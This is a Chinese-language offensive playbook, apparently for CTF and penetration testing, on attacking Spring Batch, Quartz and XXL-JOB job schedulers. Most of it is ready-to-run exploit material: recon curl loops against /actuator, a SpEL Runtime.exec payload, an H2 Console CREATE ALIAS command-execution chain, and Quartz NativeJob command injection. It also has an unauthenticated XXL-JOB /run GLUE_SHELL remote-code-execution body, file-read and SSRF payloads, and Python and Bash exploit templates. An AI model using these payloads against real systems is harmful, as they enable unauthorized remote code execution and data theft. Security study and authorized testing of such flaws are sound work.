---
title: Spring Batch 与 Quartz 定时任务注入
categories: ["web"]
topics: ["Spring Batch", "Quartz", "jobParameters SpEL", "JobDataMap 注入", "XXL-JOB 执行器"]
signals: ["spring.batch", "jobParameters", "QRTZ_JOB_DETAILS", "quartz", "xxl-job"]
load_when: 目标出现 Spring Batch / Quartz / XXL-JOB 痕迹（/actuator 里的 jobLauncher、QRTZ_ 表、9999 端口执行器）时，用于定位任务触发口、jobParameters 求值点与调度器未授权。
---

# Spring Batch 与 Quartz 定时任务注入

> **适用版本**：Spring Batch 4.x / 5.x（Spring Boot 2.x / 3.x）；Quartz 2.2–2.3.x 与 1.8（老 API）；XXL-JOB 2.x 执行器。Spring Boot 3.x 对 Batch 的自动配置有调整，个别属性名需核实。
> **最后更新**：2026-12-06
> **覆盖**：Spring Batch 的启动路径与 jobParameters 边界（含 SpEL 求值落点判定）、/actuator 与 H2 Console 附带面、Quartz 未授权调度与 JobDataMap/NativeJob 注入、XXL-JOB 执行器 `/run` 未授权 RCE、JDBC JobStore 表落点。
> **参考**：Spring Batch 官方参考与 Javadoc、Quartz 官方文档、XXL-JOB 文档与源码（EmbeddedServer）、H2 Console 文档。

**目录**
- [识别与 Triage](#识别与-triage)
- [核心知识点](#核心知识点)
- [攻击链与解题流程](#攻击链与解题流程)
- [常见变体与绕过](#常见变体与绕过)
- [工具与脚本模板](#工具与脚本模板)
- [易错点与验证](#易错点与验证)
- [进阶方向](#进阶方向)
- [参考来源](#参考来源)

## 识别与 Triage

**第一信号**：`/actuator/env` 或 `/actuator/configprops` 里出现 `spring.batch.*`（`spring.batch.job.enabled`、`spring.batch.job.names`、`spring.batch.jdbc.initialize-schema`）；`/actuator/beans` 里出现 `jobLauncher`、`jobRepository`、`jobExplorer`、`SchedulerFactoryBean`、`quartzScheduler`。数据库里有 `BATCH_JOB_INSTANCE`、`BATCH_JOB_EXECUTION`、`QRTZ_JOB_DETAILS`、`QRTZ_TRIGGERS` 这几张表是最硬的证据。

XXL-JOB 另有独立指纹：执行器 9999 端口 `GET /beat` 返回 JSON，管理端是独立的 `xxl-job-admin` 应用（路径 `/xxl-job-admin`、页面里 `xxl-job` 静态资源）。

5 分钟命令清单：

```bash
u=http://target:8080

# 1) 技术栈痕迹
curl -s "$u/actuator/env"   | grep -oiE '"(spring\.batch[^"]*|spring\.quartz[^"]*)"' | sort -u
curl -s "$u/actuator/beans" | grep -oiE '"(jobLauncher|jobRepository|jobExplorer|quartzScheduler|schedulerFactoryBean)"' | sort -u
curl -s "$u/actuator/configprops" | head -c 1500

# 2) 常见自研任务入口（字典）
for p in /batch /job /jobs /quartz /scheduler /task /tasks /admin/job /api/job/run; do
  echo "$p -> $(curl -s -o /dev/null -w '%{http_code}' -m 4 "$u$p")"
done

# 3) H2 console（Batch demo 常开）
curl -s -o /dev/null -w 'h2 %{http_code}\n' -m 4 "$u/h2-console"

# 4) XXL-JOB 执行器
for h in "$u" http://target:9999; do
  echo "== $h"; curl -s -m 4 "$h/beat"; echo
done
# XXL-JOB 管理端
curl -s -o /dev/null -w 'admin %{http_code}\n' -m 4 "$u/xxl-job-admin"
```

| 现象 | 推断 |
| --- | --- |
| `/actuator/env` 有 `spring.batch.job.names` | 应用启动即跑批量任务，jobParameters 可能由外部注入 |
| `/actuator/beans` 有 `jobLauncher` 且 `/batch` 类端点 200 | 存在自研触发接口，重点看参数如何进 `JobParameters` |
| `/h2-console` 200 且数据源为 `jdbc:h2:mem:*` | Batch demo 典型形态，H2 `CREATE ALIAS` 直通 RCE |
| 数据库见过 `QRTZ_JOB_DETAILS` / `BATCH_JOB_EXECUTION` | 有调度/批量历史，任务可被写库持久化污染 |
| 9999 端口 `/beat` 返回 `{"code":200}` | XXL-JOB 执行器可达，`/run` 大概率未授权 |
| `/xxl-job-admin` 有登录页 | 管理端有认证，但执行器侧可能仍裸奔（两套鉴权独立） |
| `/actuator/env` 里 `xxl.job.accessToken` 为空串 | 执行器不校验 token（需核实该版本行为），`/run` 直接可用 |

## 核心知识点

### Spring Batch 的启动路径与外部触发面

Batch 的 job 只有三种被触发方式（已验证：官方文档）：应用启动时由 `JobLauncherApplicationRunner` 按 `spring.batch.job.names` 自动跑；代码里 `jobLauncher.run(job, jobParameters)`；或外部调度器（Quartz/XXL-JOB/Spring Scheduler）调起。第三种最常见于真实项目，也最常被做成 HTTP 接口。

判定"能不能从外部触发"的顺序：先看 `/actuator/env` 的 `spring.batch.job.names`（决定启动跑哪些），再看有没有接收入参的自研 controller（`/batch/run?job=xx&param=yy` 这类），最后看 `/actuator/beans` 里 `jobLauncher` 的实现类型（`SimpleJobLauncher` / `TaskExecutorJobLauncher`，后者异步，注入后立刻返回）。

`JobParameters` 的构造是关键点：参数必须以 `-name=value` 形式存在且带 `identifying=true` 才会进 `BATCH_JOB_EXECUTION_PARAMS`；同名不同值的 job 实例会被当成新实例。这个语义差异常被用来"重放"带恶意参数的任务实例。

### jobParameters 的边界：取值 vs 求值

必须把一个常见误解钉死（已验证：框架默认行为）：`@Value("#{jobParameters['file']}")` 是**用 SpEL 从 jobParameters 里取值**，表达式本身是开发者在注解里写死的，用户传入的字符串只是被当作**值**放进上下文，不会二次求值。所以"jobParameters 里塞 `T(java.lang.Runtime)...` 就能 RCE"在纯框架层面不成立。

真正构成注入的落点只有三类（需逐项实测确认）：

1. **应用自己拼表达式**：`spelParser.parseExpression(jobParameters.getString("expr")).getValue()`，或把参数拼进 `"#{ ... " + param + " ... }"` 再交给 `SpelExpressionParser`。命中即可用 `T(java.lang.Runtime).getRuntime().exec('id')`。
2. **监听器/后处理器二次求值**：`JobExecutionListener`、`StepExecutionListener`、`@StepScope` bean 初始化时对任意字符串做 `parseExpression`。
3. **参数直接当路径/URL**：`new FileSystemResource(jobParameters.getString("file"))`、`new URL(param)` —— 这是最普遍的真实问题，产出任意文件读/写与 SSRF，不是 SpEL 但同样致命。

判定方法：把 SQL/表达式类 payload 塞进每个参数名跑一遍，观察是否出现 500 + SpEL 解析异常（`EL1005E`、`SpelEvaluationException`、`EL1008E`）。**有异常回显 = 参数被送进了 SpEL 解析器**，这是最可靠的指纹，比盲猜 execution 结果靠谱得多。

### /actuator 与 H2 Console：Batch 的附带暴露面

Batch demo（含官方 `gs-batch-processing`）默认用内存 H2 并常开启 console：`spring.h2.console.enabled=true`，路径 `/h2-console`，连接串 `jdbc:h2:mem:testdb`、用户名 `sa`、空密码。

H2 console 的利用链（已验证：公开且稳定）：登录 console → 执行
```sql
CREATE ALIAS IF NOT EXISTS EXEC AS $$ void exec(String c) throws Exception { Runtime.getRuntime().exec(c); } $$;
CALL EXEC('id');
```
H2 2.x 需要 ADMIN 权限且远程访问要显式 `-webAllowOthers`（在 `spring.datasource.url` 里加参数），H2 1.4.x 更宽松 —— 版本差异需实测。拿不到 console 时，`/actuator/env` 里的 `spring.datasource.username/password` 仍可用于直连数据库。

Actuator 侧的 Batch 端点：主流版本**没有**内置 `/actuator/batch`（官方端点列表里不存在，属"需核实/多数资料为误传"）；真实可用的 job 列表/启动接口基本都是业务自己写的，或来自 Spring Cloud Data Flow 的 `/tasks/executions`。看到有人声称 `/actuator/batch` 可用，先在目标上实测 404 再决定。

### Quartz 的暴露面：Monitor、自研 API 与调度表

Quartz 本身不带 Web 控制台；暴露面来自三处：

- **老版本 contrib 的 Quartz Monitor**：`org.quartz.ui.web.QuartzInitializerServlet`，路径形如 `/quartz/monitor`，能列出 job/trigger 并支持操作（仅出现在很老的 Quartz 1.x 发行包/示例中，现代项目几乎不见，需核实）。
- **自研调度管理接口**：`POST /job/add`，body 含 `jobName`、`jobGroup`、`cronExpression`、`jobClass`、`jobDataMap`。这是 CTF 与真实项目里最常见的形态。
- **JDBC JobStore 表**：`QRTZ_JOB_DETAILS`（`JOB_NAME`、`JOB_CLASS_NAME`、`JOB_DATA`）、`QRTZ_TRIGGERS`（`TRIGGER_NAME`、`JOB_NAME`、`TRIGGER_STATE`）、`QRTZ_CRON_TRIGGERS`（`CRON_EXPRESSION`）。拿到 DB 写权限（SQLi/弱口令/泄露的凭据）即可插入任务。

### JobDataMap 注入与 NativeJob

Quartz 用 `JobFactory` 反射实例化 `JobDetail.getJobClass()`，然后把 `JobDataMap` 灌进实例属性。攻击面因此有两个：

1. **`jobClass` 可控**：能指定任意"实现了 `org.quartz.Job` 的类"。如果 classpath 上有 `quartz-jobs` 模块，`org.quartz.jobs.NativeJob` 会把 JobDataMap 里的 `command` 当系统命令执行 —— 这是最干净的一条（依赖：`NativeJob` 在 classpath、`jobClass` 未被白名单限制、JobDataMap 可控）。同类还有 `org.quartz.jobs.ee.mail.SendMailJob`（可发信/SSRF）。
2. **`JobDataMap` 可控但 `jobClass` 固定**：只能打业务 job 自身属性，例如把 `inputFile` 改成 `/etc/passwd`、把 `targetUrl` 改成内网地址，做文件读取/SSRF，而不是 RCE。

若只能写库（不能调 API），`JOB_DATA` 是序列化的 `JobDataMap`。Quartz 反序列化该字段时若 classpath 上存在可用 gadget（commons-collections 等）即可能 RCE —— 这条链依赖具体 Quartz 版本与反序列化过滤策略，**属仅推测/需实测**，不要当成通杀结论。

### XXL-JOB 执行器未授权（9999）与 GLUE 模式

XXL-JOB 是"调度中心 + 执行器"结构，执行器内置 Jetty/Netty `EmbeddedServer`，默认 9999 端口，对外暴露 5 个接口：

| 路径 | 作用 | 攻击价值 |
| --- | --- | --- |
| `/beat` | 心跳 | 指纹确认 |
| `/idleBeat` | 空闲检测 | 判断执行器是否在忙 |
| `/run` | 触发任务 | **核心，GLUE 模式下直接给源码** |
| `/kill` | 杀任务 | DoS |
| `/log` | 拉取任务日志 | 泄露历史命令与回显 |

`/run` 的 body 里 `glueType` 决定执行方式：`GLUE_SHELL`、`GLUE_PYTHON`、`GLUE_NODEJS`、`GLUE_POWERSHELL`、`GLUE_GROOVY`、`BEAN`。当 `glueType=GLUE_SHELL` 且 `glueSource` 可控时，执行器把源码写成脚本文件并执行 —— 无需任何 jobId 存在性校验即可 RCE（公开 EXP 广泛，属已验证类）。2.2.0 之后引入 `xxl.job.accessToken`，非空则请求头需带 token；**默认值为空且为空时不校验**（具体小版本行为需核实）。

## 攻击链与解题流程

### Step 1 定位技术栈与可用入口

**目的**：把"应用用了 Batch/Quartz/XXL-JOB"变成"我从哪个 URL 能触发任务"。

**命令**：
```bash
u=http://target:8080
curl -s "$u/actuator/env" | grep -oE 'spring\.batch[^"]*' | sort -u
curl -s "$u/actuator/beans" | grep -oE '"(jobLauncher|jobRepository|quartzScheduler)"' | sort -u
for p in /batch /batch/run /job /job/run /quartz /scheduler /task/run; do
  printf '%s %s\n' "$p" "$(curl -s -o /dev/null -w '%{http_code}' -m 4 "$u$p")"
done
```

**前提**：至少 `/actuator` 或某管理入口可读。都不可读时只能靠盲字典 + 报错差异。

**失败分支**：全是 404 → 换 `spring.batch.job.enabled=false` 的"只注册不跑"部署，任务入口可能藏在业务 API 里，去翻 JS bundle 与 `/actuator/mappings`；`/actuator` 整个 401 → 先解决 actuator 鉴权（同族文档的凭据/泄露手法）。

### Step 2 打 jobParameters 的求值点

**目的**：确认参数是否被送进 SpEL/路径/URL 解析器，并据此选 payload。

**命令**：
```bash
u=http://target:8080
# 先探"是否求值"：故意塞语法错误，看有没有 SpEL 解析异常回显
curl -s -i "$u/batch/run?job=importUserJob&p=%23%7B%7B" | head -40
# 命中异常后换真 payload（URL 编码一次）
curl -s "$u/batch/run" --data-urlencode 'job=importUserJob' \
     --data-urlencode 'p=T(java.lang.Runtime).getRuntime().exec("id")'
# 路径型落点
curl -s "$u/batch/run" --data-urlencode 'job=importUserJob' \
     --data-urlencode 'p=file:/etc/passwd'
```

**前提**：Step 1 找到接收参数的触发接口；参数名从 `/actuator/env`、JS、报错提示或 `BATCH_JOB_EXECUTION_PARAMS` 里的历史值推断。

**失败分支**：参数被忽略（`BATCH_JOB_EXECUTION_PARAMS` 无记录）→ 说明参数没进 `JobParameters`，换字段名或改 JSON body；返回 400 且提示类型不符 → 参数被强转 `long`/`Date`，换数值型测试；`#{...}` 完全不报错 → 该参数只做客串拼接，不构成 SpEL，转 Step 3/4。

### Step 3 借 H2 Console 或数据源直连落地 RCE

**目的**：当 SpEL 落点不存在时，把"Batch 的 demo 数据库"变成执行点。

**命令**：
```bash
# 浏览 console，抄走 JDBC URL / 用户名
curl -s -c ck.txt "$u/h2-console" | grep -oE 'jdbc:h2:[^"<]*' | head
# 用拿到的 URL 登录后执行（console 内）
# CREATE ALIAS IF NOT EXISTS EXEC AS $$ void exec(String c) throws Exception { Runtime.getRuntime().exec(c); } $$;
# CALL EXEC('id');
```
```bash
# 若 console 不可用，用 env 里的凭据直连
curl -s "$u/actuator/env" | grep -oE '"spring.datasource.(url|username|password)"[^,]*'
```

**前提**：`spring.h2.console.enabled=true` 或数据源凭据泄露；H2 允许远程 console（`-webAllowOthers`）或本地可达。

**失败分支**：console 403/404 → 试 `/h2-console/`、`/h2`、`/console`；登录报 "Remote connections not allowed" → 需在 URL 加 `;FORBID_CREATION=FALSE` 之类不生效，改直连；H2 2.x 拒绝 `CREATE ALIAS` → 换 `CREATE TRIGGER`/`CREATE FUNCTION` 或降级思路，改打其他面。

### Step 4 打 Quartz 的调度接口与 JobDataMap

**目的**：在调度器里注册一个"我的任务"，或篡改已有任务的 dataMap。

**命令**：
```bash
u=http://target:8080
# a) 任意 jobClass + NativeJob（依赖 quartz-jobs 在 classpath）
curl -s -X POST "$u/job/add" -H 'Content-Type: application/json' -d '{
  "jobName":"pwn","jobGroup":"default","cronExpression":"0/10 * * * * ?",
  "jobClass":"org.quartz.jobs.NativeJob",
  "jobDataMap":{"command":"id > /tmp/pwn.txt"}
}'
# b) jobClass 不可控时，篡改已有任务的参数（文件读取/SSRF）
curl -s -X POST "$u/job/update" -H 'Content-Type: application/json' -d '{
  "jobName":"importJob","jobGroup":"default","jobDataMap":{"inputFile":"/etc/passwd"}
}'
```

**前提**：调度管理接口未授权；`jobClass` 未白名单；`NativeJob` 在 classpath（需实测确认，不在则退化为参数注入）。

**失败分支**：返回 "class not found" → `NativeJob` 不在 classpath，换 `org.quartz.jobs.ee.mail.SendMailJob` 或退回 b；返回 "job already exists" → 先 `/job/delete` 或换 name；接口需要管理员 Cookie → 转 CSRF/越权组合；只有 DB 写权限 → 直接 `INSERT INTO QRTZ_JOB_DETAILS`，但触发需 `QRTZ_TRIGGERS` 同步且 `SCHED_NAME` 对齐。

### Step 5 XXL-JOB 执行器一键 RCE

**目的**：在 9999 端口执行器上直接跑命令，拿回显。

**命令**：
```bash
e=http://target:9999
curl -s "$e/beat"; echo

body=$(cat <<'JSON'
{"jobId":1,"executorHandler":"","executorParams":"","executorBlockStrategy":"SERIAL_EXECUTION",
 "executorTimeout":0,"logId":1,"logDateTime":1586629003729,"glueType":"GLUE_SHELL",
 "glueSource":"id; uname -a; cat /flag 2>/dev/null","glueUpdatetime":1586629003727,
 "broadcastIndex":0,"broadcastTotal":1}
JSON
)
curl -s -X POST "$e/run" -H 'Content-Type: application/json' -d "$body"; echo
# 回显看 /log
curl -s -X POST "$e/log" -H 'Content-Type: application/json' \
  -d '{"logDateTim":1586629003729,"logId":1,"fromLineNum":1}'
```

**前提**：执行器端口可达（9999 或自定义 `xxl.job.executor.port`）；`accessToken` 为空或已知；`glueType` 未被服务端限制。

**失败分支**：`{"code":500,"msg":"The access token is wrong."}` → 需要 token，从 `/actuator/env` 的 `xxl.job.accessToken` 或管理端源码里找；`{"code":500,"msg":"glueType is not support"}` → 试 `GLUE_PYTHON`/`GLUE_GROOVY`/`BEAN`；`/run` 200 但 `/log` 无内容 → 任务异步，等 3–5 秒再拉，或改用 `GLUE_SHELL` 里写文件到 web 目录做回显。

## 常见变体与绕过

- **参数名固定型**：`JobParameters` 常被包成 `-run.id=`、`-job.name=`、`-input.file=`；被忽略时看 `BATCH_JOB_EXECUTION_PARAMS` 历史行，直接复用真实参数名。
- **`spring.batch.job.names` 只能启动时生效**：改 `/actuator/env` 不会让 job 跑起来，必须配 Spring Cloud `/actuator/refresh` 或重启，别把"改成功"当"执行成功"。
- **`SimpleEvaluationContext` 限制**：若应用显式用 `SimpleEvaluationContext`（禁 `T()`、禁构造函数），payload 退化为属性链读取（`${spring.datasource.password}` 之类），仍可做信息泄露。
- **Quartz `jobClass` 白名单**：白名单只校验前缀 `com.corp.job.` 时，试 `com.corp.job...` 与 `..` 穿越式类名；注意 `Class.forName` 不接受路径穿越，白名单本身也常是 `startsWith` 可被绕（`com.corp.job/../../org.quartz...` 无效，但 `com.corp.jobXorg.quartz` 类名不合法 —— 这类思路多为死路，别浪费时间）。
- **cron 非法被拒**：`cronExpression` 校验严格时用 `0 0/1 * * * ?`（每秒）逐步放宽，或改用 `SimpleTrigger` 的 `repeatInterval`。
- **XXL-JOB token 存在但弱**：默认 `accessToken` 为空或样例值 `default_token`，先试常见值再放弃。
- **管理端 vs 执行器两套鉴权**：`/xxl-job-admin` 要登录，不代表执行器要；反过来执行器有 token，不代表管理端不能弱口令登录后改 GLUE 源码（那条路更稳，改完等调度触发）。
- **Spring Cloud Data Flow 变体**：`POST /tasks/executions?name=job1`、`/jobs/executions` 若未授权，等于任意 job 启动器，参数走 `--xxx=yyy`（会进 jobParameters）。

## 工具与脚本模板

### 依赖与版本

| 工具 | 版本/说明 | 用途 |
| --- | --- | --- |
| curl | ≥7.75 | 全部 HTTP 探测，`--data-urlencode` 处理 payload |
| python3 | ≥3.8 | 批量参数 fuzz、日志轮询 |
| jq | ≥1.6（可选） | 解析 `/actuator/env`、`/log` 响应 |
| H2 Console | 目标自带（H2 1.4/2.x） | `CREATE ALIAS` 执行系统命令 |
| sqlmap / 手工 SQL | 任意 | 打 `QRTZ_*`、`BATCH_*` 表 |
| xxl-job-exploit 类脚本 | 社区 | `/run` + GLUE 一把梭（先用本文最小 body 复现） |
| ysoserial / gadget 链 | 视 classpath | `JOB_DATA` 反序列化（仅推测可行） |

### 模板 1：Batch jobParameters 求值点探测

```python
#!/usr/bin/env python3
# usage: python3 batch_probe.py http://target:8080 /batch/run importUserJob p q run.id
import sys, urllib.parse, urllib.request

base, path, job = sys.argv[1], sys.argv[2], sys.argv[3]
params = sys.argv[4:] or ["p", "param", "inputFile", "run.id"]
probes = {
    "syntax": "#{",
    "spel":   'T(java.lang.Runtime).getRuntime().exec("id")',
    "path":   "file:/etc/passwd",
    "url":    "http://127.0.0.1:80/",
}
for name in params:
    for kind, val in probes.items():
        q = urllib.parse.urlencode({"job": job, name: val})
        req = urllib.request.Request(f"{base}{path}?{q}")
        try:
            with urllib.request.urlopen(req, timeout=10) as r:
                body = r.read(2000).decode("utf-8", "replace")
                flag = any(k in body for k in
                           ("EL100", "SpelEvaluationException", "Failed to evaluate",
                            "FileNotFound", "Connection refused"))
                print(f"[{kind}] {name}: {r.status} {'HIT' if flag else ''}")
        except Exception as e:
            print(f"[{kind}] {name}: ERR {e}")
```

### 模板 2：XXL-JOB 执行器 `/run` 最小复现

```bash
#!/usr/bin/env bash
# usage: ./xxl.sh http://target:9999 "id; uname -a"
E=${1%/}; CMD=${2:-id}
TS=$(date +%s%3N)
read -r -d '' B <<JSON
{"jobId":1,"executorHandler":"","executorParams":"","executorBlockStrategy":"SERIAL_EXECUTION",
 "executorTimeout":0,"logId":1,"logDateTime":$TS,"glueType":"GLUE_SHELL",
 "glueSource":"$CMD","glueUpdatetime":$TS,"broadcastIndex":0,"broadcastTotal":1}
JSON
echo "[*] /beat"; curl -s -m 5 "$E/beat"; echo
echo "[*] /run";  curl -s -m 10 -X POST "$E/run" -H 'Content-Type: application/json' -d "$B"; echo
sleep 3
echo "[*] /log";  curl -s -m 10 -X POST "$E/log" -H 'Content-Type: application/json' \
  -d "{\"logDateTim\":$TS,\"logId\":1,\"fromLineNum\":1}"; echo
```

## 易错点与验证

| 易错点 | 症状 | 验证方法 |
| --- | --- | --- |
| 认为 jobParameters 天然是 SpEL 注入 | 塞 `T(...)` 毫无反应 | 先塞 `#{` 看是否回 `EL1005E` 类异常；无异常即无求值点 |
| 把"改配置"当"跑任务" | `spring.batch.job.names` 改了但库里无新 `BATCH_JOB_EXECUTION` | 查 `BATCH_JOB_EXECUTION` 最新 `START_TIME`；Batch 参数化启动需显式 launcher |
| 假定存在 `/actuator/batch` | 404 反复试路径 | 直接对比官方 Actuator 端点列表；存在与否以实测 404/200 为准 |
| 只测 `/beat` 就断言执行器可用 | `/beat` 200 但 `/run` 500 | 必须用 `/run` 返回 `code:200` 或 `/log` 有内容作证据 |
| `glueSource` 带引号导致 JSON 破损 | `/run` 400 或执行半截命令 | 用 `jq -n --arg` 或 heredoc 生成 body；命令里避免裸双引号 |
| H2 2.x 上 `CREATE ALIAS` 失败 | `Function "EXEC" not found` | 看 H2 版本（console 页脚/`select h2version()`）；换 `CREATE TRIGGER` 思路或改直连批处理 |
| JobDataMap 改完任务不生效 | 库里 `JOB_DATA` 已变，行为没变 | 需同时置 `QRTZ_TRIGGERS.TRIGGER_STATE='WAITING'` 并让 scheduler 重新加载（`scheduler.rescheduleJob`） |
| 以为 `jobClass` 随便填 | `ClassCastException: not a Job` | 只能填实现 `org.quartz.Job` 的类；`NativeJob` 是少数可用现成类 |

## 进阶方向

- **BATCH_JOB_EXECUTION_PARAMS 作为情报源**：历史参数里常有 `--file=/data/xxx`、`--url=http://内网`，可反推内网拓扑与业务字段名，比盲 fuzz 精准。
- **JobRepository 写库投毒**：直接改写 `BATCH_STEP_EXECUTION.CONTEXT`（序列化 map）在下次重启时被反序列化，属仅推测/需实测的高危方向。
- **Quartz `JobDataMap` 序列化链**：`JOB_DATA` BLOB 的反序列化点配合 classpath gadget（commons-collections / rome 等），需先确认 Quartz 版本是否启用 `Serializable` 与有无 `ObjectInputFilter`。
- **XXL-JOB 管理端弱口令 → 改 GLUE 源码**：比执行器直连更隐蔽（走正常调度链路，日志看起来像业务任务）。
- **与 actuator 链组合**：`/actuator/env` 改 `spring.datasource.url` 指向攻击者 MySQL（`allowLoadLocalInfile`）或 H2 远程，把"读配置"升级为"换数据源"，再借 Batch 启动时的 `initialize-schema` 落 SQL。

## 参考来源

1. Spring Batch 参考文档 — https://docs.spring.io/spring-batch/reference/index.html（访问于 2026-12-06）
2. Spring Batch Javadoc：JobParameters — https://docs.spring.io/spring-batch/docs/current/api/org/springframework/batch/core/JobParameters.html（访问于 2026-12-06）
3. Spring Guide：Creating a Batch Service — https://spring.io/guides/gs/batch-processing/（访问于 2026-12-06）
4. Quartz Scheduler 官方文档 — https://www.quartz-scheduler.org/documentation/（访问于 2026-12-06）
5. Quartz JDBC JobStore 表结构与配置 — https://www.quartz-scheduler.org/documentation/quartz-2.3.0/configuration/ConfigJobStoreTX.html（访问于 2026-12-06）
6. XXL-JOB 官方文档（执行器与 GLUE 模式） — https://www.xuxueli.com/xxl-job/（访问于 2026-12-06）
7. xuxueli/xxl-job GitHub（EmbeddedServer `/run` 实现） — https://github.com/xuxueli/xxl-job（访问于 2026-12-06）
8. H2 Database：CREATE ALIAS 与 Console — https://www.h2database.com/html/features.html（访问于 2026-12-06）
9. Spring Boot Actuator 端点列表 — https://docs.spring.io/spring-boot/reference/actuator/endpoints.html（访问于 2026-12-06）
